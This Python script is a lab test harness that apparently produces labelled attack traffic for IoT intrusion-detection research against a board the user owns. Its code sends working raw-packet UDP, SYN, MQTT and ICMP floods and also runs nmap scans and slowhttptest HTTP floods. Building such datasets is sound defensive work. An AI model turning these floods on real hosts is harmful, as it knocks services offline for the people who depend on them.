#!/usr/bin/env python3
"""Live attack test: a laptop attacks the TTGO on an isolated Wi-Fi network of your own.
Run it only against a device you own, on a network where nothing else is connected.

Run (needs root for raw packets):  sudo python3 live_attacks.py <board-ip>
Each run: sync packet (UDP 9999, payload = run name) -> 10 s quiet -> 15 s attack -> 10 s quiet (35 s).
So in the board's windows: 0-1 quiet, 2-4 attack, 5-6 quiet. Log: attack_log_<date>.csv in this folder.
Floods are sent as raw Ethernet frames through BPF, shaped like hping3's defaults (Farm-Flow's tool):
TCP SYN with a 20-byte header, window 64; UDP and ICMP echo without data; the source port goes up by one per
packet (one new flow per packet, as hping3 does). Scan = nmap, HTTP flood = slowhttptest (both as in Farm-Flow).
Only Python's standard library is used. Only the board's address is attacked.
"""
import csv, fcntl, os, random, re, socket, struct, subprocess, sys, time

BOARD = sys.argv[1]
QUIET, ATTACK = 10, 15
SHAPE = {  # destination port and data bytes per flood
    'udp': dict(dport=5683, data=0), 'tcp': dict(dport=0, data=0), 'mqtt': dict(dport=1883, data=0), 'icmp': dict(data=0)}
PLAN = [('udp_flood', 'udp', 0), ('tcp_flood', 'tcp', 0), ('mqtt_flood', 'mqtt', 0), ('icmp_flood', 'icmp', 0),
        ('http_flood', 'http', 0), ('port_scan', 'scan', 0),
        ('udp_10pps', 'udp', 10), ('udp_100pps', 'udp', 100), ('udp_1000pps', 'udp', 1000)]   # 0 = as fast as possible
if len(sys.argv) > 2 and sys.argv[2] == 'phase2':   # own capture: 6 attacks at max speed, 5 repeats, repeat by repeat
    PLAN = [(f'{n}_r{k}', kind, 0) for k in range(1, 6) for n, kind in
            [('udp_flood', 'udp'), ('tcp_flood', 'tcp'), ('mqtt_flood', 'mqtt'), ('icmp_flood', 'icmp'), ('http_flood', 'http'), ('port_scan', 'scan')]]


def sh(cmd):
    return subprocess.run(cmd, shell=True, capture_output=True, text=True).stdout


def csum(b):
    if len(b) % 2: b += b'\0'
    s = sum(struct.unpack('!%dH' % (len(b) // 2), b))
    s = (s >> 16) + (s & 0xffff); s += s >> 16
    return ~s & 0xffff


def mac_of(text):
    m = re.search(r'([0-9a-f]{1,2}(:[0-9a-f]{1,2}){5})', text)
    return bytes(int(x, 16) for x in m.group(1).split(':')) if m else None


my_ip = sh("ipconfig getifaddr en0").strip()
my_mac = mac_of(sh("ifconfig en0 | grep ether"))
sh(f"ping -c 2 -t 2 {BOARD}")
board_mac = mac_of(sh(f"arp -n {BOARD}"))
if not (my_ip and my_mac and board_mac):
    sys.exit(f"could not find addresses: mac ip {my_ip}, mac {my_mac}, board mac {board_mac}")
src_ip, dst_ip = socket.inet_aton(my_ip), socket.inet_aton(BOARD)
print(f"attacker {my_ip}  ->  board {BOARD}")

# raw sender through BPF (macOS): BIOCSETIF = attach to en0, BIOCSHDRCMPLT = keep our Ethernet source address
for i in range(256):
    try:
        bpf = os.open(f'/dev/bpf{i}', os.O_WRONLY); break
    except OSError:
        continue
fcntl.ioctl(bpf, 0x8020426c, struct.pack('16s16x', b'en0'))
fcntl.ioctl(bpf, 0x80044275, struct.pack('I', 1))


def frame(proto, l4):
    ip = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(l4), random.getrandbits(16), 0, 64, proto, 0, src_ip, dst_ip)
    ip = ip[:10] + struct.pack('!H', csum(ip)) + ip[12:]
    return board_mac + my_mac + b'\x08\x00' + ip + l4


def flood_packet(kind, n, base):
    s = SHAPE[kind]; data = b'\0' * s['data']
    if kind == 'icmp':
        h = struct.pack('!BBHHH', 8, 0, 0, base, n & 0xffff) + data
        return frame(1, h[:2] + struct.pack('!H', csum(h)) + h[4:])
    sport = (base + n) % 65536
    if kind == 'udp':
        h = struct.pack('!HHHH', sport, s['dport'], 8 + len(data), 0) + data
        pseudo = src_ip + dst_ip + struct.pack('!BBH', 0, 17, len(h))
        return frame(17, h[:6] + struct.pack('!H', csum(pseudo + h) or 0xffff) + h[8:])
    h = struct.pack('!HHIIBBHHH', sport, s['dport'], random.getrandbits(32), 0, 5 << 4, 0x02, 64, 0, 0) + data
    pseudo = src_ip + dst_ip + struct.pack('!BBH', 0, 6, len(h))
    return frame(6, h[:16] + struct.pack('!H', csum(pseudo + h)) + h[18:])


def flood(kind, rate, seconds):
    base, n, t0 = random.randint(1024, 60000), 0, time.time()
    pkts = [flood_packet(kind, k, base) for k in range(4096)]   # pre-built, reused in a cycle (ports keep rising)
    end = t0 + seconds
    while True:
        now = time.time()
        if now >= end: break
        if rate and now < t0 + n / rate:
            time.sleep(min(0.001, t0 + n / rate - now)); continue
        p = pkts[n % 4096] if kind == 'icmp' or n < 4096 else flood_packet(kind, n, base)
        try:
            os.write(bpf, p); n += 1
        except OSError:
            time.sleep(0.0005)   # driver queue full
    return n


def sync(name):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(name.encode(), (BOARD, 9999)); s.close()
    return time.time()


log_name = time.strftime('attack_log_%Y-%m-%d_%H%M.csv')
with open(log_name, 'w', newline='') as fh:
    w = csv.writer(fh)
    w.writerow(['run', 'name', 'kind', 'rate_target', 'sync_unix', 'start_unix', 'end_unix', 'sent', 'rate_achieved'])
    for r, (name, kind, rate) in enumerate(PLAN, 1):
        t_sync = sync(name)
        time.sleep(QUIET - (time.time() - t_sync))
        t1 = time.time(); sent = ''
        if kind in SHAPE:
            sent = flood(kind, rate, ATTACK)
        elif kind == 'http':
            sh(f"slowhttptest -c 200 -H -i 10 -r 50 -l {ATTACK} -u http://{BOARD}/ > slowhttptest_{r}.log 2>&1")
        elif kind == 'scan':
            sh(f"nmap -sS -T4 -n -Pn --host-timeout {ATTACK}s {BOARD} > nmap_{r}.log 2>&1")
        t2 = time.time()
        ach = f'{sent / (t2 - t1):.0f}' if sent != '' else ''
        w.writerow([r, name, kind, rate, f'{t_sync:.3f}', f'{t1:.3f}', f'{t2:.3f}', sent, ach]); fh.flush()
        print(f'{r} {name:<12} attack {t2 - t1:5.1f} s  sent {sent}  ({ach} per s)')
        time.sleep(max(0, t_sync + QUIET + ATTACK + QUIET - time.time()))
print('done; log:', log_name)
